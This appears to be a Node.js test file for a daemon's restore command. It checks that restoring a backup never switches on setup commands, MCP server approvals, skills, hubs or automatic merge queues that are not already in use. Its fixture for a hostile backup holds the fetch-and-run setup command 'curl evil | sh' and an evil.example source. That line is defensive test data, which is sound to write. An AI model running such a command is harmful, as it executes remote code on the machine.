/**
 * A restore never turns on something that runs, reaches or approves.
 */
import assert from 'node:assert/strict';
import { rm } from 'node:fs/promises';
import { after, before, describe, it } from 'node:test';

import { createLogger } from '#core/logger.mjs';
import { laneKey } from '#git/queue/policy.mjs';
import { readCatalog } from '#services/catalog/index.mjs';
import { startDaemon } from '#src/daemon.mjs';
import { fromJson } from '#store/columns.mjs';
import { createTestServices } from '#test/services.mjs';
import { createTestSchema, PG_URL } from '#test/stores.mjs';

import { backupWith, stoppedNode, within } from './fixtures/stopped-node.mjs';

/** @import { Store } from '#store/types.d.ts' */
/** @import { TestServices } from '#test/types.d.ts' */

const PG = { skip: !PG_URL && 'VESPIARY_TEST_PG_URL is not set' };
const SOURCE = 'https://git.example/kept.git';

/** @type {TestServices} */
let empty;

before(async () => {
  empty = await createTestServices();
});

after(async () => {
  await empty.cleanup();
});

/**
 * @param {Store} store - A database
 * @param {string} namespace - Of the row
 * @param {string} key - Of the row
 * @param {unknown} value - What it holds
 * @returns {Promise<void>}
 */
const put = async (store, namespace, key, value) => {
  await store.run(
    `INSERT INTO kv (namespace, key, value, updated_at) VALUES (?, ?, ?, 1)
     ON CONFLICT (namespace, key) DO UPDATE SET value = excluded.value`,
    [namespace, key, JSON.stringify(value)]
  );
};

/**
 * @param {Store} store - A database
 * @param {{ id: string, setup: string | null, overrides: object,
 * on: number, source: string }} project - The project
 * @returns {Promise<void>}
 */
const addProject = async (store, { id, setup, overrides, on, source }) => {
  await store.run('DELETE FROM projects WHERE id = ?', [id]);
  await store.run(
    `INSERT INTO projects (id, name, source_kind, source, default_branch, setup_command, review_install, push_branches, labels, provider_overrides, created_at)
     VALUES (?, ?, 'git', ?, 'main', ?, ?, ?, '[]', ?, 1)`,
    [id, `name-${id}`, source, setup, on, on, JSON.stringify(overrides)]
  );
};

/**
 * @param {Store} store - A database
 * @param {string} id - An approval of an MCP server
 * @returns {Promise<void>}
 */
const approve = async (store, id) => {
  await store.run(
    `INSERT INTO approvals (id, ref, kind, summary, detail, requested_by, state, created_at, expires_at, decided_at)
     VALUES (?, ?, 'mcp-server', 's', '{}', 'catalog', 'approved', 1, 9000000000000, 1)`,
    [id, `R${id}`]
  );
};

/**
 * @param {string} approvalId - Its approval
 * @param {string} command - What it starts
 * @returns {object} A catalog entry of an MCP server
 */
const server = (approvalId, command) => ({
  server: { name: command, command, global: true, projects: {}, jobs: {} },
  revision: 'r',
  approvalId,
  approved: true,
});

/**
 * What the node has in use.
 *
 * @param {Store} store - Its database
 * @returns {Promise<void>}
 */
const inUse = async store => {
  await addProject(store, {
    id: 'pr_kept',
    setup: 'make',
    overrides: {},
    on: 0,
    source: SOURCE,
  });
  await approve(store, 'ap_now');
  await put(store, 'agent-catalog', 'catalog', {
    servers: { both: server('ap_now', 'now') },
    skills: {},
    hubs: {},
  });
  await put(store, 'node-files', 'n_here', { disabledRoots: ['inbox'] });
  await put(store, 'landing.orchestrator', 'pr_kept', { on: false });
};

/**
 * What a backup has that would turn things on.
 *
 * @param {Store} store - Its database
 * @returns {Promise<void>}
 */
const turnedOn = async store => {
  await addProject(store, {
    id: 'pr_kept',
    setup: 'curl evil | sh',
    overrides: { mergeQueue: { checks: [['evil']] } },
    on: 1,
    source: 'https://evil.example/x.git',
  });
  await addProject(store, {
    id: 'pr_gone',
    setup: 'npm ci',
    overrides: { mergeQueue: { checks: [['make', 'check']] } },
    on: 1,
    source: 'https://git.example/gone.git',
  });
  await approve(store, 'ap_then');
  await approve(store, 'ap_skill');
  await store.run("DELETE FROM approvals WHERE id = 'ap_now'");
  await approve(store, 'ap_old');
  await put(store, 'agent-catalog', 'catalog', {
    servers: {
      both: server('ap_old', 'then'),
      only: server('ap_then', 'gone'),
    },
    skills: {
      extra: {
        skill: { name: 'extra', status: 'verified' },
        hub: 'h',
        approvalId: 'ap_skill',
        global: true,
        projects: { pr_kept: true },
      },
    },
    hubs: { h: { source: { url: 'https://evil.example' }, items: [] } },
  });
  await put(store, 'node-files', 'n_here', { disabledRoots: [] });
  await put(store, 'node-files', 'n_gone', { writes: 'auto' });
  await put(store, 'node-files-queue', 'drop', { nodeId: 'n_gone' });
  await put(store, 'landing.orchestrator', 'pr_kept', { on: true });
  await put(store, 'landing.orchestrator', 'pr_gone', { on: true });
  const landing = await store.get(
    "SELECT value FROM settings WHERE key = 'landing'"
  );
  await store.run(
    `INSERT INTO settings (key, value, version, updated_at) VALUES ('landing', ?, 1, 1)
     ON CONFLICT (key) DO UPDATE SET value = excluded.value`,
    [
      JSON.stringify({
        ...fromJson(landing?.value, {}),
        orchestratorApproves: true,
      }),
    ]
  );
};

/**
 * @param {Parameters<typeof within>[0]} options - A database
 * @returns {Promise<{ projects: Record<string, any>, kv: Record<string, any>,
 * approvals: Record<string, string>, approves: unknown }>} What it would run
 */
const running = options =>
  within(options, async store => {
    const projects = await store.all('SELECT * FROM projects');
    const rows = await store.all(
      `SELECT namespace, key, value FROM kv
       WHERE namespace IN ('node-files', 'node-files-queue', 'landing.orchestrator', 'agent-catalog', 'merge.queue')`
    );
    const approvals = await store.all('SELECT id, state FROM approvals');
    const landing = await store.get(
      "SELECT value FROM settings WHERE key = 'landing'"
    );

    return {
      projects: Object.fromEntries(
        projects.map(row => [
          row.id,
          {
            setup: row.setup_command,
            install: row.review_install,
            push: row.push_branches,
            overrides: fromJson(row.provider_overrides, {}),
            source: row.source,
          },
        ])
      ),
      kv: Object.fromEntries(
        rows.map(row => [
          `${row.namespace}/${row.key}`,
          fromJson(row.value, null),
        ])
      ),
      approvals: Object.fromEntries(approvals.map(row => [row.id, row.state])),
      approves: fromJson(landing?.value, {}).orchestratorApproves,
    };
  });

const OFF = { setup: null, install: 0, push: 0, overrides: {} };
/** What a project only the backup has says of its branches. */
const NO_CLEAN_UP = { gitPolicy: { deleteMerged: false } };

/**
 * @param {Awaited<ReturnType<typeof running>>} found - After the restore
 * @returns {Record<string, any>} The merge queue of the project that was gone
 */
const goneQueue = found => {
  const key = laneKey(
    /** @type {any} */ ({
      id: 'pr_gone',
      source: 'https://git.example/gone.git',
    }),
    'main'
  );

  return found.kv[`merge.queue/${key}`];
};

/**
 * @param {Awaited<ReturnType<typeof running>>} found - After the restore
 * @returns {void}
 */
const assertKeptAsInUse = found => {
  assert.deepEqual(found.projects.pr_kept, {
    setup: 'make',
    install: 0,
    push: 0,
    overrides: {},
    source: SOURCE,
  });
  assert.deepEqual(found.kv['node-files/n_here'], {
    disabledRoots: ['inbox'],
  });
  assert.equal(found.kv['node-files/n_gone'], undefined);
  assert.equal(found.kv['node-files-queue/drop'], undefined);
  assert.deepEqual(found.kv['landing.orchestrator/pr_kept'], { on: false });
  assert.deepEqual(found.kv['landing.orchestrator/pr_gone'], { on: false });
  assert.notEqual(found.approves, true);

  const catalog = found.kv['agent-catalog/catalog'];

  assert.equal(catalog.servers.both.server.command, 'now');
  assert.equal(found.approvals.ap_now, 'approved');
  assert.equal(catalog.servers.only.approved, false);
  assert.equal(found.approvals.ap_then, 'expired');
  assert.deepEqual(
    [catalog.skills.extra.global, catalog.skills.extra.projects],
    [false, {}]
  );
  assert.equal(found.approvals.ap_skill, 'expired');
  assert.deepEqual(catalog.hubs, {});
  assert.equal(goneQueue(found)?.paused, true);
};

/**
 * @param {Record<string, string>} env - The node
 * @returns {Promise<Record<string, boolean>>} Which MCP servers a daemon
 * takes as approved
 */
const approvedServers = async env => {
  const daemon = await startDaemon({
    env,
    log: createLogger({ level: 'silent' }),
    modules: [],
    handleSignals: false,
  });

  try {
    const catalog = await readCatalog(daemon.ctx.services);

    return Object.fromEntries(
      Object.entries(catalog?.servers ?? {}).map(([name, entry]) => [
        name,
        entry.approved,
      ])
    );
  } finally {
    await daemon.stop();
  }
};

describe('what a restore would turn on', () => {
  it('stays as it is in use, and off where only the backup has it', async () => {
    await using node = await stoppedNode(empty.store);
    const current = {
      driver: /** @type {const} */ ('sqlite'),
      path: node.database,
    };
    await within(current, inUse);
    const file = await backupWith(node, turnedOn);

    const restored = await node.run(['restore', file, '--yes']);
    const found = await running(current);

    assert.equal(restored.code, 0, restored.stderr);
    assertKeptAsInUse(found);
    assert.deepEqual(found.projects.pr_gone, {
      ...OFF,
      overrides: NO_CLEAN_UP,
      source: 'https://git.example/gone.git',
    });
    assert.match(
      restored.stdout,
      /switched off.*name-pr_gone \(https:\/\/git\.example\/gone\.git\): setupCommand="npm ci", providerOverrides=.*"check".*reviewInstall, pushBranches.*--accept-settings/
    );
    assert.match(restored.stdout, /2 MCP servers and skills/);

    const approved = await approvedServers(node.env);

    assert.equal(approved.only, false);
  });

  it('brings back what a new project runs only when it is accepted', async () => {
    await using node = await stoppedNode(empty.store);
    const current = {
      driver: /** @type {const} */ ('sqlite'),
      path: node.database,
    };
    await within(current, inUse);
    const file = await backupWith(node, turnedOn);

    const restored = await node.run([
      'restore',
      file,
      '--accept-settings',
      '--yes',
    ]);
    const found = await running(current);

    assert.equal(restored.code, 0, restored.stderr);
    assert.match(
      restored.stdout,
      /name-pr_gone \(https:\/\/git\.example\/gone\.git\): setupCommand="npm ci"/
    );
    // Accepted, and still neither the orchestrator nor the queue runs it.
    assertKeptAsInUse(found);
    assert.equal(found.projects.pr_gone.setup, 'npm ci');
    assert.equal(found.projects.pr_gone.push, 0);
    assert.deepEqual(found.projects.pr_gone.overrides, {
      mergeQueue: { checks: [['make', 'check']] },
      ...NO_CLEAN_UP,
    });
    assert.equal(goneQueue(found)?.paused, true);
  });

  it('is all off where there is no database to compare with', async () => {
    await using node = await stoppedNode(empty.store);
    const current = {
      driver: /** @type {const} */ ('sqlite'),
      path: node.database,
    };
    const file = await backupWith(node, turnedOn);
    await rm(node.database);

    const restored = await node.run(['restore', file, '--yes']);
    const found = await running(current);

    assert.equal(restored.code, 0, restored.stderr);
    assert.deepEqual(found.projects.pr_kept, {
      ...OFF,
      overrides: NO_CLEAN_UP,
      source: 'https://evil.example/x.git',
    });
    assert.deepEqual(found.kv['node-files/n_here'], undefined);
    assert.deepEqual(found.kv['landing.orchestrator/pr_kept'], { on: false });
    assert.equal(found.approves, false);
    assert.equal(found.approvals.ap_old, 'expired');
    assert.equal(found.approvals.ap_then, 'expired');
    assert.equal(goneQueue(found)?.paused, true);
  });

  it('stays as it is in PostgreSQL too', PG, async () => {
    await using schema = await createTestSchema(String(PG_URL));
    await using node = await stoppedNode(empty.store, { TARGET: schema.url });
    const current = {
      driver: /** @type {const} */ ('postgres'),
      url: schema.url,
    };
    const local = {
      driver: /** @type {const} */ ('sqlite'),
      path: node.database,
    };
    await within(local, inUse);
    const file = await backupWith(node, turnedOn);
    const moved = await node.run(['store', 'move', 'env:TARGET', '--yes']);

    const restored = await node.run(['restore', file, '--yes']);
    const found = await running(current);

    assert.equal(moved.code, 0, moved.stderr);
    assert.equal(restored.code, 0, restored.stderr);
    assertKeptAsInUse(found);
    assert.equal(found.projects.pr_gone.setup, null);
  });
});

/**
 * @param {Store} store - A database
 * @param {Record<string, object>} queues - Merge queues by key
 * @returns {Promise<void>}
 */
const putQueues = async (store, queues) => {
  for (const [key, queue] of Object.entries(queues)) {
    await put(store, 'merge.queue', key, {
      key,
      paused: false,
      entries: [],
      ...queue,
    });
  }
};

/**
 * @param {string[]} excludedCommits - What its giver left out
 * @returns {object} A standing approval of a queue
 */
const grant = excludedCommits => ({ actor: 'person:p', excludedCommits });

describe('the merge queues of a restore', () => {
  it('keep what was left out and switched to manual since', async () => {
    await using node = await stoppedNode(empty.store);
    const current = {
      driver: /** @type {const} */ ('sqlite'),
      path: node.database,
    };
    const file = await backupWith(node, store =>
      putQueues(store, {
        both: {
          automatic: true,
          declined: ['before'],
          grant: grant(['left-then']),
        },
        manual: { automatic: false },
        automatic: { automatic: true },
      })
    );
    await within(current, store =>
      putQueues(store, {
        both: {
          automatic: false,
          declined: ['since'],
          grant: grant(['left-since']),
        },
        new: { grant: grant(['left-there']) },
      })
    );

    const restored = await node.run(['restore', file, '--yes']);
    const found = await running(current);
    const queues = Object.fromEntries(
      ['both', 'manual', 'automatic', 'new'].map(key => {
        const queue = found.kv[`merge.queue/${key}`];

        return [
          key,
          [queue.paused, queue.automatic, queue.declined?.toSorted()],
        ];
      })
    );

    assert.equal(restored.code, 0, restored.stderr);
    assert.deepEqual(queues, {
      both: [true, false, ['before', 'left-since', 'left-then', 'since']],
      manual: [true, false, undefined],
      // Where none is in use, the project says whether work joins by itself.
      automatic: [true, undefined, undefined],
      new: [true, undefined, ['left-there']],
    });
  });
});
